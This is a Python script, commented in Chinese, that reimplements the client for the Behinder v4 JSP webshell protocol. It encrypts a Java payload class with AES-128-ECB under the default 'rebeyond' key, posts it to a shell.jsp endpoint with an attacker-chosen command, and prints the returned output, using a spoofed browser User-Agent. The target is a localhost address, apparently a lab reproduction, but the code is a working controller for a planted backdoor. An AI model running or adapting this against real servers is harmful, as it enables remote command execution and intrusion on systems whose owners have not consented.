#!/usr/bin/env python3
"""冰蝎 v4 JSP 协议客户端（stdlib 复现）

JSP shell 的机制和 PHP 不同：
  - PHP: POST 加密的 PHP 源码 -> 服务端 eval
  - JSP: POST 加密的 Java class 字节码 -> 服务端用自定义 ClassLoader 加载，
         调用 equals(pageContext) -> payload 在里面执行系统命令并回显
  加密同样是 AES-128-ECB + base64，密钥 MD5("rebeyond") 前16位。
"""
import base64
import hashlib
import subprocess
import sys
import urllib.request
from urllib.parse import quote

KEY = hashlib.md5(b"rebeyond").hexdigest()[:16]
SHELL_URL = "http://127.0.0.1:8922/shell.jsp"
CLASS_PATH = "java/payload/Cmd.class"


def enc(data):
    p = subprocess.run(["openssl", "enc", "-aes-128-ecb", "-e", "-K", KEY.encode().hex(), "-nosalt"],
                       input=data, capture_output=True, check=True)
    return base64.b64encode(p.stdout).decode()


def execute(cmd):
    class_bytes = open(CLASS_PATH, "rb").read()
    body = enc(class_bytes)
    url = SHELL_URL + "?c=" + quote(cmd)
    req = urllib.request.Request(
        url, data=body.encode(),
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               "AppleWebKit/537.36 Chrome/99.0.4844.74 Safari/537.36"},
        method="POST")
    resp = urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "replace")
    # 我们写的 payload 用 base64 明文回显（真实冰蝎是 AES 加密回显）
    return base64.b64decode(resp).decode("utf-8", "replace") if resp.strip() else "(空响应)"


if __name__ == "__main__":
    cmd = " ".join(sys.argv[1:]) or "id"
    print("[*] 目标:", SHELL_URL)
    print("[*] class 大小:", len(open(CLASS_PATH, "rb").read()), "字节")
    print("[*] 命令:", cmd)
    print("=" * 50)
    print(execute(cmd))
